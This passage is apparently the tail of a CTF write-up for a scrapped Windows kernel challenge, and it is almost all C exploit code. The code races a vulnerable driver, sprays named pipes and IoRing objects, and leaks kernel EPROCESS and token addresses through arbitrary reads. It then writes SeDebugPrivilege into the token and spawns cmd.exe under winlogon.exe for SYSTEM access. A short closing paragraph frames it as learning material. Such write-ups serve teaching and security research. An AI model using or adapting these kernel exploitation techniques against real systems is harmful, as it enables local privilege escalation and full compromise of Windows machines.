		query(hWriteThread, 35, &suspendCnt, sizeof(ULONG), NULL);
	} while (suspendCnt == 0);
	keepSpamming = FALSE;
	if (suspendCnt > 0) {
		printf("suspended thread check in windbg\n");
		getchar();
		if (race1Succeeded) {
			freeObject(vulndriver, ioctl); 
			char* dummybuf = calloc(1, 0x100); DWORD written = 0;
			for (int i = 0; i < 0x1000; i++) {
				createNPFSPIPE(i + 0x1000);
				createNPFSENTRY(dummybuf, LENGTHOFDQE, i + 0x1000);
			}
		}
		getchar();
		ResumeThread(hWriteThread);
	}
	while (race1Succeeded){}
	char* buf = 0; ULONGLONG mdl;
	for (int i = 0x1000; i < 0x2000; i++) {
		buf = calloc(1, 0x1000);
		DWORD bytesAvail; DWORD bytesRead; DWORD bytesLeft;
		PeekNamedPipe(ph[i].r, buf, 0x1000, &bytesRead, &bytesAvail, &bytesLeft);
		if (bytesRead == 0x1000) {
			printf("found our overwritten pipe %d\n", i);
			dumpBuffer(buf, 0x1000);
			mdl=findMdlPointer(buf);
		}
	}
	return mdl;

}

//race 2 & 3 leak eprocess and token
ULONGLONG arbRead(HANDLE vulndriver, pNtDeviceIoControlFile ioctl, pNtQueryInformationThread query,ULONGLONG addr,DWORD length) {
	sprayIORING(0x1000);
	freeIoRingEntry(0);
	allocateObject(vulndriver,ioctl,0);
	keepSpamming = TRUE; race1Succeeded = TRUE;
	char* outbuffer = calloc(1, 0x20);
	*(ULONGLONG*)(outbuffer) = addr;
	*(ULONG*)(outbuffer + 8) = length;
	*(USHORT*)(outbuffer + 12) = 1;
	*(ULONG*)(outbuffer + 16) = 0;
	*(ULONGLONG*)(outbuffer + 24) = 0;

	WRITEARGS args = {
		.hVulnDriver = vulndriver,
		.len = 32+1,
		.outbuffer = outbuffer,
		.ioctl = ioctl
	};
	for (int i = 0; i < 100; i++) {
		CreateThread(NULL, 0, contentionThread, &args, 0, NULL);
	}
	Sleep(100);
	hWriteThread = CreateThread(NULL, 0, writeToObject, &args, 0, NULL);
	Sleep(1);
	SuspendThread(hWriteThread);
	printf("write thread handle value : %d\n", hWriteThread);
	ULONG suspendCnt = 0;
	do {
		query(hWriteThread, 35, &suspendCnt, sizeof(ULONG), NULL);
	} while (suspendCnt == 0);
	keepSpamming = FALSE;
	if (suspendCnt > 0) {
		printf("suspended thread check in windbg\n");
		freeObject(vulndriver, ioctl); sprayIORING(0x1000);
		getchar();
		ResumeThread(hWriteThread);
	}
	while (race1Succeeded) {};
	for (int i = 0; i < 0x1000; i++) {
		DWORD submittedEntries = 0;
		IORING_HANDLE_REF handleRef = IoRingHandleRefFromHandle(g_arbReadFile);
		IORING_BUFFER_REF bufferRef = IoRingBufferRefFromIndexAndOffset(0, 0);
		BuildIoRingWriteFile(ior[i].ring, handleRef, bufferRef, 8, 0, FILE_WRITE_FLAGS_NONE, NULL, IOSQE_FLAGS_NONE);
		if (FAILED(SubmitIoRing(ior[i].ring, 1, 500, &submittedEntries))) {
			printf("Failed submitting IO ring: 0x%x\n", GetLastError());
			exit(0);
		}
		IORING_CQE cqe = { 0 };
		PopIoRingCompletion(ior[i].ring, &cqe);
		char* outputbuffer = calloc(1, 8); DWORD num;
		SetFilePointer(g_arbReadFile, 0, NULL, FILE_BEGIN);
		ReadFile(g_arbReadFile, outputbuffer, 8, &num, NULL);
		if (*(unsigned char*)(outputbuffer + 0x7) == 0xff) {
			printf("addr leaked: %llx\n", *(ULONGLONG*)outputbuffer);
			return *(ULONGLONG*)outputbuffer;
		}
	}
}

//race 4 enable SeDebugPriv
ULONGLONG arbWriteToToken(HANDLE vulndriver, pNtDeviceIoControlFile ioctl, pNtQueryInformationThread query, ULONGLONG addr, DWORD length) {
	sprayIORING(0x1000);
	freeIoRingEntry(0);
	allocateObject(vulndriver, ioctl, 0);
	keepSpamming = TRUE; race1Succeeded = TRUE;
	char* outbuffer = calloc(1, 0x20);
	*(ULONGLONG*)(outbuffer) = addr;
	*(ULONG*)(outbuffer + 8) = length;
	*(USHORT*)(outbuffer + 12) = 1;
	*(ULONG*)(outbuffer + 16) = 0;
	*(ULONGLONG*)(outbuffer + 24) = 0;

	WRITEARGS args = {
		.hVulnDriver = vulndriver,
		.len = 32 + 1,
		.outbuffer = outbuffer,
		.ioctl = ioctl
	};
	for (int i = 0; i < 100; i++) {
		CreateThread(NULL, 0, contentionThread, &args, 0, NULL);
	}
	Sleep(100);
	hWriteThread = CreateThread(NULL, 0, writeToObject, &args, 0, NULL);
	Sleep(1);
	SuspendThread(hWriteThread);
	printf("write thread handle value : %d\n", hWriteThread);
	ULONG suspendCnt = 0;
	do {
		query(hWriteThread, 35, &suspendCnt, sizeof(ULONG), NULL);
	} while (suspendCnt == 0);
	keepSpamming = FALSE;
	if (suspendCnt > 0) {
		printf("suspended thread check in windbg\n");
		freeObject(vulndriver, ioctl); sprayIORING(0x1000);
		getchar();
		ResumeThread(hWriteThread);
	}
	while (race1Succeeded) {};
	char sedebugpriv_buf[0x18] = { 0 };
	*(ULONGLONG*)(sedebugpriv_buf) = 0x0000000602980000;
	*(ULONGLONG*)(sedebugpriv_buf +0X8) = 0x0000000000900000;
	*(ULONGLONG*)(sedebugpriv_buf + 0x10) = 0x40900000;
	DWORD num;
	WriteFile(g_arbWriteFile, &sedebugpriv_buf, 0x18, &num, NULL);
	for (int i = 0; i < 0x1000; i++) {
		DWORD submittedEntries = 0;
		IORING_HANDLE_REF handleRef = IoRingHandleRefFromHandle(g_arbWriteFile);
		IORING_BUFFER_REF bufferRef = IoRingBufferRefFromIndexAndOffset(0, 0);
		BuildIoRingReadFile(ior[i].ring, handleRef, bufferRef, 0x18, 0, NULL, IOSQE_FLAGS_NONE);
		if (FAILED(SubmitIoRing(ior[i].ring, 1, 500, &submittedEntries))) {
			printf("Failed submitting IO ring: 0x%x\n", GetLastError());
			exit(0);
		}
		IORING_CQE cqe = { 0 };
		PopIoRingCompletion(ior[i].ring, &cqe);
	}
}

void privesc() {
	HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	DWORD pid = 4;
	if (hSnap == INVALID_HANDLE_VALUE) return 0;

	PROCESSENTRY32W pe32;
	pe32.dwSize = sizeof(PROCESSENTRY32W);

	if (Process32FirstW(hSnap, &pe32)) {
		do {
			if (_wcsicmp(pe32.szExeFile, L"winlogon.exe") == 0) {
				DWORD processSessionId = 0;
				if (ProcessIdToSessionId(pe32.th32ProcessID, &processSessionId) && processSessionId == WTSGetActiveConsoleSessionId()) {
					pid = pe32.th32ProcessID;
					break;
				}
			}
		} while (Process32NextW(hSnap, &pe32));
	}

	CloseHandle(hSnap);
	printf("pid: %d\n", pid);
	HANDLE ph = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pid);
	HANDLE ctoken;
	if (!ph) { printf("failed or sum\n"); return; }
	int error = 0; BOOLEAN status; size_t size = 0; LPVOID lpValue = NULL;
	STARTUPINFOEX si;
	ZeroMemory(&si, sizeof(si));
	si.StartupInfo.cb = sizeof(si);
	si.lpAttributeList = NULL;
	PROCESS_INFORMATION pi;
	ZeroMemory(&pi, sizeof(pi));

	do
	{
		status = InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
		error = GetLastError();

		if (!status)
		{
			if (si.lpAttributeList != NULL)
				HeapFree(GetProcessHeap(), 0, si.lpAttributeList);

			si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)
				HeapAlloc(GetProcessHeap(), 0, size);

			ZeroMemory(si.lpAttributeList, size);
		}

	} while (!status && error == ERROR_INSUFFICIENT_BUFFER);


	// Update the thread attribute with the parent process handle
	do
	{
		if (!status)
		{
			printf("[-] Failed to initialize thread attribute list.\n");
			printf("    |-> %lu\n", error);
			break;
		}

		lpValue = HeapAlloc(GetProcessHeap(), 0, sizeof(HANDLE));

		memcpy(lpValue, &ph, sizeof(HANDLE));

		status = UpdateProcThreadAttribute(
			si.lpAttributeList,
			0,
			PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
			lpValue,
			sizeof(HANDLE),
			NULL,
			NULL
		);

		if (!status)
		{
			error = GetLastError();
			printf("[-] Failed to update thread attribute.\n");
			printf("    |-> %lu\n", error);
			break;
		}

		// Create a new process using the specified command line
		status = CreateProcessA(
			NULL,
			"cmd.exe",
			NULL,
			NULL,
			FALSE,
			EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
			NULL,
			NULL,
			&si.StartupInfo,
			&pi
		);
		getchar();
		if (!status)
		{
			error = GetLastError();
			printf("[-] Failed to create new process.\n");
			printf("    |-> %lu\n", error);
		}
		else
		{
			printf("[+] New process is created successfully.\n");
			printf("    |-> PID : %lu\n", pi.dwProcessId);
			printf("    |-> TID : %lu\n", pi.dwThreadId);

			CloseHandle(pi.hThread);
			CloseHandle(pi.hProcess);
		}

	} while (FALSE);


	// Clean up allocated memory
	if (lpValue != NULL)
		HeapFree(GetProcessHeap(), 0, lpValue);

	if (si.lpAttributeList != NULL)
		HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
	getchar();
}


int main() {	
	HANDLE vulndriver;
	initFile();
	sprayNPFS();
	sprayIORING(0x1000);
	pNtCreateFile createfile = (pNtCreateFile)GetProcAddress(
		GetModuleHandleW(L"ntdll.dll"), "NtCreateFile"
	);
	pNtDeviceIoControlFile ioctl = (pNtDeviceIoControlFile)GetProcAddress(
		GetModuleHandleW(L"ntdll.dll"), "NtDeviceIoControlFile"
	);
	pNtQueryInformationThread queryThread = (pNtQueryInformationThread)GetProcAddress(
		GetModuleHandleW(L"ntdll.dll"), "NtQueryInformationThread"
	);
	UNICODE_STRING devName = RTL_CONSTANT_STRING(L"\\Device\\FATTYDRIVER");
	OBJECT_ATTRIBUTES oa=RTL_CONSTANT_OBJECT_ATTRIBUTES(&devName,OBJ_CASE_INSENSITIVE);
	IO_STATUS_BLOCK sb = { 0 };
	createfile(&vulndriver, GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE, &oa, &sb, NULL, 0, FILE_SHARE_READ | FILE_SHARE_WRITE,
		FILE_OPEN_IF,
		0, NULL, 0);
	printf("handle value: %d\n", vulndriver);
	//free one entry
	char tmp[LENGTHOFDQE] = { 0 }; int numbytesread = 0;
	BOOLEAN status_bool=ReadFile(ph[0].r, &tmp, LENGTHOFDQE, &numbytesread, NULL);
	printf("result of freeing: %d\n", status_bool);
	allocateObject(vulndriver,ioctl,1);
	getchar();
	printf("racing");
	ULONGLONG mdl=race1(vulndriver, ioctl, queryThread);
	getchar();
	ULONGLONG eproc=arbRead(vulndriver,ioctl,queryThread,mdl+0x10,8);
	ULONGLONG token = arbRead(vulndriver, ioctl, queryThread, eproc + offsetToken, 8);
	token = (token >> 4) << 4;
	printf("token address %llx\n", token);
	arbWriteToToken(vulndriver, ioctl, queryThread, token + offsetpriv, 0x18);
	getchar();
	privesc();
}
```
Well, this challenge was intended to be a easy windows kernel pwn challenge but i don't think it would've been solvable in 7 hours which was the finals duration considering setup of windows VM and allat soo it got scrapped ultimately. However, I hope you learnt some stuff that you can use in future exploitation.
